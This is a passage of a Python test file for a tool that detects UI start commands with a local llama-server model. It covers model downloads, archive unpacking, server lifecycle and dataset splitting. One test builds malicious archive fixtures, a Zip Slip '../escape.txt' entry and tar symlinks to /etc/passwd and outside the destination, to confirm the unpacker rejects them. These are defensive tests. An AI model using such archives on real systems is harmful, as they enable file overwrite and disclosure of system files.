            elif mode["response"] == "empty":
                content = json.dumps({"targets": [], "gaps": []})
            else:
                content = "{not valid json"
            payload = json.dumps({"choices": [{"message": {"content": content}}]}).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        base_url = f"http://127.0.0.1:{server.server_port}"
        model = ui.LlamaServerModel(endpoint=f"{base_url}/v1", model_name="minicpm-ui", api_key="local-key")
        assert model.endpoint == base_url
        assert model.health() is True

        packet = ui.ContextPacket(
            stack=ui.normalize_stack(["vite"]),
            modules=(ui.ModuleNode(name="web", root=".", tool="npm", manifest="package.json", technologies=("vite",)),),
            paths=("package.json",),
            files=(ui.FileSnippet(path="package.json", content='{"scripts": {"dev": "vite"}}'),),
        )
        detected = ui.detect(packet, root=tmp_path, model=model)
        assert detected.state == "ran"
        assert len(detected.targets) == 2
        assert detected.targets[0].command == ui.StartCommand(argv=("npm", "run", "dev"), cwd=".", port=5173)
        assert detected.targets[1].command is None
        assert [g.kind for g in detected.gaps] == [ui.COMMAND_REJECTED_GAP_KIND]
        assert seen_requests[0]["path"] == "/v1/chat/completions"
        assert seen_requests[0]["auth"] == "Bearer local-key"
        assert seen_requests[0]["body"]["temperature"] == 0.0
        assert seen_requests[0]["body"]["response_format"]["type"] == "json_schema"

        # CLI --model-url invokes LlamaServerModel end-to-end.
        pkt_file = tmp_path / "pkt.json"
        pkt_file.write_text(json.dumps(packet.to_dict()), encoding="utf-8")
        cli_out = io.StringIO()
        assert ui.main(["detect", str(pkt_file), "--model-url", base_url], stdout=cli_out) == 0
        cli_json = json.loads(cli_out.getvalue())
        assert cli_json["state"] == "ran" and cli_json["targets"][0]["name"] == "Demo Web"

        # HTTP 503 degrades safely to state='stub' with ui_model_error (never false no_ui).
        mode["response"] = "http_error"
        errored = ui.detect(packet, root=tmp_path, model=model)
        assert errored.state == "stub"
        assert errored.targets == ()
        assert [g.kind for g in errored.gaps] == [ui.MODEL_ERROR_GAP_KIND]

        # Pure no-UI answer (HTTP 200 with targets=[]) returns state='ran'.
        mode["response"] = "empty"
        no_ui = ui.detect(packet, root=tmp_path, model=model)
        assert no_ui.state == "ran"
        assert no_ui.targets == ()
        assert no_ui.gaps == ()

        # Env factory honors DAODAN_UI_MODEL_URL.
        monkeypatch.delenv(ui.ENV_URL, raising=False)
        assert ui.LlamaServerModel.from_env() is None
        monkeypatch.setenv(ui.ENV_URL, base_url)
        env_model = ui.LlamaServerModel.from_env()
        assert env_model is not None and env_model.endpoint == base_url
    finally:
        server.shutdown()
        server.server_close()


def _make_fake_llama_bin(directory: Path, name: str, script_source: str) -> Path:
    """Create a cross-platform runnable fake `llama-server` executable backed by Python."""
    import os
    import sys

    directory.mkdir(parents=True, exist_ok=True)
    if os.name == "nt":
        py_path = directory / f"{name}_impl.py"
        py_path.write_text(script_source, encoding="utf-8")
        cmd_path = directory / f"{name}.cmd"
        cmd_path.write_text(f'@"{sys.executable}" "{py_path}" %*\r\n', encoding="utf-8")
        return cmd_path
    exe_path = directory / name
    exe_path.write_text(f"#!{sys.executable}\n{script_source}", encoding="utf-8")
    exe_path.chmod(0o755)
    return exe_path


def test_download_verified_and_safe_archive_unpack(tmp_path: Path) -> None:
    import hashlib
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import tarfile
    import threading
    import zipfile

    payload = b"gguf-verified-model-bytes-v1"
    good_sha = hashlib.sha256(payload).hexdigest()
    bad_sha = "0" * 64
    hits = {"count": 0}

    class FileHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):  # noqa: A002
            return

        def do_GET(self):
            hits["count"] += 1
            self.send_response(200)
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)

    srv = ThreadingHTTPServer(("127.0.0.1", 0), FileHandler)
    port = srv.server_address[1]
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        url = f"http://127.0.0.1:{port}/model.gguf"
        dest = tmp_path / "cache" / "model.gguf"
        got = ui.download_verified(url, dest, sha256=good_sha)
        assert got == dest
        assert ui.verify_sha256(dest, good_sha) is True
        assert ui.file_sha256(dest) == good_sha
        assert hits["count"] == 1

        # Second download is an idempotent cache hit with zero HTTP requests.
        got_cached = ui.download_verified(url, dest, sha256=good_sha)
        assert got_cached == dest
        assert hits["count"] == 1

        # Mismatched SHA-256 fails closed and writes no file.
        tampered = tmp_path / "cache" / "tampered.gguf"
        with pytest.raises(ValueError, match="sha256 mismatch"):
            ui.download_verified(url, tampered, sha256=bad_sha)
        assert not tampered.exists()

        # Plain HTTP to non-loopback and embedded credentials are rejected.
        with pytest.raises(ValueError, match="https"):
            ui.download_verified("http://example.com/model.gguf", tampered, sha256=good_sha)
        with pytest.raises(ValueError, match="credentials"):
            ui.download_verified("https://user:pass@example.com/model.gguf", tampered, sha256=good_sha)
    finally:
        srv.shutdown()
        srv.server_close()

    # Zip Slip and Tar Slip archives are rejected; clean archives unpack safely.
    good_zip = tmp_path / "good.zip"
    with zipfile.ZipFile(good_zip, "w") as zf:
        zf.writestr("bin/llama-server", b"fake-bin")
        zf.writestr("bin/libllama.so", b"fake-lib")
    out_zip = tmp_path / "out-zip"
    ui.unpack_archive_safe(good_zip, out_zip)
    assert (out_zip / "bin" / "llama-server").read_bytes() == b"fake-bin"
    assert (out_zip / "bin" / "libllama.so").read_bytes() == b"fake-lib"

    evil_zip = tmp_path / "evil.zip"
    with zipfile.ZipFile(evil_zip, "w") as zf:
        zf.writestr("../escape.txt", b"boom")
    with pytest.raises(ValueError, match="escapes destination"):
        ui.unpack_archive_safe(evil_zip, tmp_path / "out-evil-zip")

    evil_tar = tmp_path / "evil.tar.gz"
    with tarfile.open(evil_tar, "w:gz") as tf:
        info = tarfile.TarInfo(name="link")
        info.type = tarfile.SYMTYPE
        info.linkname = "/etc/passwd"
        tf.addfile(info)
    with pytest.raises(ValueError, match="unsafe entry"):
        ui.unpack_archive_safe(evil_tar, tmp_path / "out-evil-tar")

    # Relative escaping symlink in tarball is rejected, while internal shared-library symlinks unpack cleanly.
    rel_evil_tar = tmp_path / "rel-evil.tar.gz"
    with tarfile.open(rel_evil_tar, "w:gz") as tf:
        info = tarfile.TarInfo(name="bin/escape")
        info.type = tarfile.SYMTYPE
        info.linkname = "../../outside"
        tf.addfile(info)
    with pytest.raises(ValueError, match="unsafe entry"):
        ui.unpack_archive_safe(rel_evil_tar, tmp_path / "out-rel-evil")

    good_tar = tmp_path / "good.tar.gz"
    with tarfile.open(good_tar, "w:gz") as tf:
        lib_bytes = b"fake-libllama-so"
        lib_info = tarfile.TarInfo(name="llama-b12924/libllama.so.0")
        lib_info.size = len(lib_bytes)
        tf.addfile(lib_info, io.BytesIO(lib_bytes))
        sym_info = tarfile.TarInfo(name="llama-b12924/libllama.so")
        sym_info.type = tarfile.SYMTYPE
        sym_info.linkname = "libllama.so.0"
        tf.addfile(sym_info)
    out_tar = tmp_path / "out-tar"
    ui.unpack_archive_safe(good_tar, out_tar)
    assert (out_tar / "llama-b12924" / "libllama.so.0").read_bytes() == lib_bytes
    assert (out_tar / "llama-b12924" / "libllama.so").read_bytes() == lib_bytes


def test_managed_llama_server_lifecycle_and_cli(tmp_path: Path) -> None:
    fake_server_code = """
import json
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer

args = sys.argv[1:]
port = int(args[args.index("--port") + 1])
host = args[args.index("--host") + 1]

class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        return
    def do_GET(self):
        if self.path == "/health":
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
            return
        self.send_response(404)
        self.end_headers()
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        self.rfile.read(length)
        payload = {
            "choices": [{
                "message": {
                    "content": json.dumps({
                        "targets": [{
                            "name": "Managed Web",
                            "technology": "react",
                            "kind": "app",
                            "surface": "web",
                            "root": ".",
                            "command": {"argv": ["npm", "run", "dev"], "cwd": ".", "port": 5173},
                        }],
                        "gaps": [],
                    })
                }
            }]
        }
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(json.dumps(payload).encode("utf-8"))

HTTPServer((host, port), Handler).serve_forever()
"""
    binary = _make_fake_llama_bin(tmp_path / "bin", "llama-server", fake_server_code)
    gguf = tmp_path / "daodan-ui.gguf"
    gguf.write_bytes(b"GGUF-stub-weights")
    packet = ui.ContextPacket(
        stack=(ui.StackEntry("react"),),
        modules=(ui.ModuleNode(name="web", root=".", tool="npm"),),
        files=(ui.FileSnippet("package.json", '{"scripts":{"dev":"vite"}}'),),
    )

    with ui.ManagedLlamaServer(binary, gguf, work_dir=tmp_path / "run", start_timeout=10.0) as client:
        assert client.endpoint.startswith("http://127.0.0.1:")
        detected = ui.detect(packet, model=client)
        assert detected.state == "ran"
        assert len(detected.targets) == 1
        assert detected.targets[0].name == "Managed Web"
        assert detected.targets[0].command == ui.StartCommand(argv=("npm", "run", "dev"), cwd=".", port=5173)

    # CLI --llama-bin + --gguf runs ManagedLlamaServer and tears it down cleanly.
    pkt_file = tmp_path / "packet.json"
    pkt_file.write_text(json.dumps(packet.to_dict()), encoding="utf-8")
    out = io.StringIO()
    assert ui.main(["detect", str(pkt_file), "--llama-bin", str(binary), "--gguf", str(gguf)], stdout=out) == 0
    assert json.loads(out.getvalue())["targets"][0]["name"] == "Managed Web"

    # Passing only --gguf without --llama-bin fails clearly with exit code 2.
    err = io.StringIO()
    assert ui.main(["detect", str(pkt_file), "--gguf", str(gguf)], stderr=err) == 2
    assert "--llama-bin and --gguf" in err.getvalue()

    # Early-crashing binary raises RuntimeError with exit code and log tail.
    crashing = _make_fake_llama_bin(
        tmp_path / "bad-bin",
        "llama-server",
        "import sys; sys.stderr.write('bad-gguf-header\\n'); sys.exit(7)\n",
    )
    server = ui.ManagedLlamaServer(crashing, gguf, work_dir=tmp_path / "run-bad", start_timeout=5.0)
    with pytest.raises(RuntimeError, match="exited early with code 7.*bad-gguf-header"):
        server.start()
    assert not server.is_running()


def test_compact_prompt_and_llama_schema_alignment():
    big_content = "x" * 3_500
    many_files = tuple(
        ui.FileSnippet(path=f"pkg{i}/README.md", content=f"cmd_{i} " + ("y" * 2_300))
        for i in range(12)
    )
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["nextjs", "storybook"]),
        modules=(
            ui.ModuleNode(name="web", root="apps/web", tool="pnpm", manifest="apps/web/package.json",
                          technologies=("nextjs",), libraries=("react",)),
        ),
        edges=(ui.ModuleEdge(source="web", target="ui", kind="workspace dependency"),),
        paths=("apps/web/package.json",),
        files=(ui.FileSnippet(path="README.md", content=big_content), *many_files),
    )

    rendered = ui.compact_prompt(packet)
    assert len(rendered) <= ui.PROMPT_MAX_CHARS
    assert rendered.endswith("[truncated]")
    assert "STACK: nextjs | storybook" in rendered
    assert "MODULES:\n- web @apps/web tool=pnpm manifest=apps/web/package.json tech=nextjs lib=react" in rendered
    assert "EDGES:\n- web -> ui (workspace dependency)" in rendered
    assert "PATHS: apps/web/package.json" in rendered
    assert ("x" * 2_401) not in rendered

    assert ui.prompt_command_grounded(["pnpm", "run", "dev"], "FILES:\n=== pkg ===\npnpm dev") is True
    assert ui.prompt_command_grounded(["mvn", "spring-boot:run"], "FILES:\n=== pom.xml ===\nspring-boot") is False

    model = ui.LlamaServerModel(endpoint="http://127.0.0.1:8080")
    payload = model.build_payload(packet.stack, context=packet, ui_kinds=ui.UI_KINDS, surfaces=ui.SURFACES)
    assert payload["messages"][1]["content"] == rendered
    schema = payload["response_format"]["json_schema"]["schema"]
    assert schema["required"] == ["targets", "gaps"]
    target_schema = schema["properties"]["targets"]["items"]
    assert target_schema["required"] == ["name", "technology", "kind", "surface", "root", "command"]
    assert target_schema["properties"]["name"] == {"type": "string", "minLength": 1}
    assert "remedy" not in schema["properties"]["gaps"]["items"]["properties"]


def test_dataset_builder_closed_names_module_matching_tech_and_frozen_test():
    builder = _load_dataset_builder()
    assert builder.canonical_target_name("app", "webview", "electron") == "Webview app"
    assert builder.canonical_target_name("docs", "web", "mkdocs") == "Documentation site"
    assert builder.canonical_target_name("workbench", "web", "storybook") == "Storybook"
    assert builder.canonical_target_name("workbench", "web", "rust") == "Workbench"

    dotnet_mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="Clean.Architecture.Web", root="src/Clean.Architecture.Web",
                           tool="dotnet", manifest="src/Clean.Architecture.Web/Web.csproj",
                           technologies=("aspnetcore",), libraries=("Ardalis.Result", "Scalar")),
        catalog_techs=frozenset({"aspnetcore"}),
    )
    hugo_mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="docs", root="docs", technologies=("hugo",)),
        catalog_techs=frozenset({"hugo"}),
    )
    dotnet_cand = builder.CandidateStart(
        interface="API reference", surface="web", unit="Clean.Architecture.Web", root=".",
        argv=("dotnet", "run", "--project", "src/Clean.Architecture.Web"), port=5000,
        declared_in="README.md:10", grade="dichiarato", whole_system=False, shell=False,
    )
    stack = list(ui.normalize_stack(["aspnetcore", "hugo"]))
    matched = builder._match_module(dotnet_cand, [dotnet_mod, hugo_mod])
    assert matched is dotnet_mod
    assert builder._resolve_technology(dotnet_cand, "docs", matched, [dotnet_mod, hugo_mod], stack) == "aspnetcore"

    # POSIX dash in a non-Python repo must not match Plotly Dash.
    dash_mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="app", root=".", technologies=("dash", "phoenix")),
        catalog_techs=frozenset({"dash", "phoenix"}),
    )
    assert builder._resolve_technology(
        builder.CandidateStart("Web app", "web", "app", ".", ("mix", "phx.server"), None, None, "dichiarato", False, False),
        "app", dash_mod, [dash_mod], list(ui.normalize_stack(["dash", "phoenix"])),
    ) == "phoenix"

    # Extract targets: closed names, ungrounded command downgraded to None + gap, duplicate shell/non-null collapsed.
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["electron"]),
        modules=(ui.ModuleNode(name="caprine", root=".", tool="npm", manifest="package.json", technologies=("electron",)),),
        paths=("package.json",),
        files=(ui.FileSnippet(path="package.json", content='{"scripts":{"start":"electron ."}}'),),
    )
    commands_doc = {
        "commands": [
            {"kind": "starts", "interface": "Desktop shell", "surface": "webview", "unit": "caprine", "root": ".",
             "argv": ["tsc", "&&", "electron", "."], "shell": True, "declared_in": "package.json:5", "grade": "dichiarato"},
            {"kind": "starts", "interface": "Messenger webview", "surface": "webview", "unit": "caprine", "root": ".",
             "argv": ["electron", "."], "declared_in": "package.json:5", "grade": "dichiarato"},
            {"kind": "starts", "interface": "Admin docs", "surface": "web", "unit": "caprine", "root": "docs",
             "argv": ["mkdocs", "serve"], "declared_in": "docs/mkdocs.yml:1", "grade": "dichiarato"},
            {"kind": "starts", "interface": "Marketing website", "surface": "web", "unit": "caprine", "root": "website",
             "argv": ["python3", "-m", "http.server", "8000"], "port": 8000, "grade": "proposto"},
        ]
    }
    packet_with_flags = ui.ContextPacket(
        stack=packet.stack,
        modules=packet.modules,
        paths=packet.paths,
        files=(ui.FileSnippet(path="package.json", content='{"scripts":{"start":"electron ."},"note":"-m 8000"}'),),
    )
    targets, gaps = builder._extract_targets("caprine", commands_doc, [
        builder.ModuleRecord(node=packet.modules[0], catalog_techs=frozenset({"electron"})),
    ], list(packet.stack), packet_with_flags)
    assert [(t.name, t.root, t.surface, t.kind, t.command is not None) for t in targets] == [
        ("Webview app", ".", "webview", "app", True),
        ("Documentation site", "docs", "web", "docs", False),
        ("Web app", "website", "web", "app", False),
    ]
    assert len(gaps) == 2 and all(g.kind == "no_start_command" for g in gaps)
    assert any("Documentation site (web) in docs" in g.detail for g in gaps)
    assert any("Web app (web) in website" in g.detail for g in gaps)

    # Frozen test split: excludes test org collisions and keeps existing train/val owners pinned.
    frozen_test = [{"id": "nowinandroid", "repo": "https://github.com/android/nowinandroid", "meta": {"surfaces": ["android"]}}]
    non_test = [
        {"id": "android-architecture", "repo": "https://github.com/android/architecture-samples", "meta": {"surfaces": ["android"]}},
        {"id": "pinned-val", "repo": "https://github.com/org-val/repo", "meta": {"surfaces": ["web"]}},
        {"id": "new-repo", "repo": "https://github.com/org-new/repo", "meta": {"surfaces": ["web"]}},
    ]
    splits, skipped = builder.assign_train_val_with_frozen_test(
        non_test, frozen_test, existing_train_val={"train": set(), "val": {"org-val"}},
    )
    assert skipped == ["android-architecture"]
    assert [r["id"] for r in splits["test"]] == ["nowinandroid"]
    assert any(r["id"] == "pinned-val" for r in splits["val"])
    assert "android-architecture" not in {r["id"] for sp in ("train", "val", "test") for r in splits[sp]}
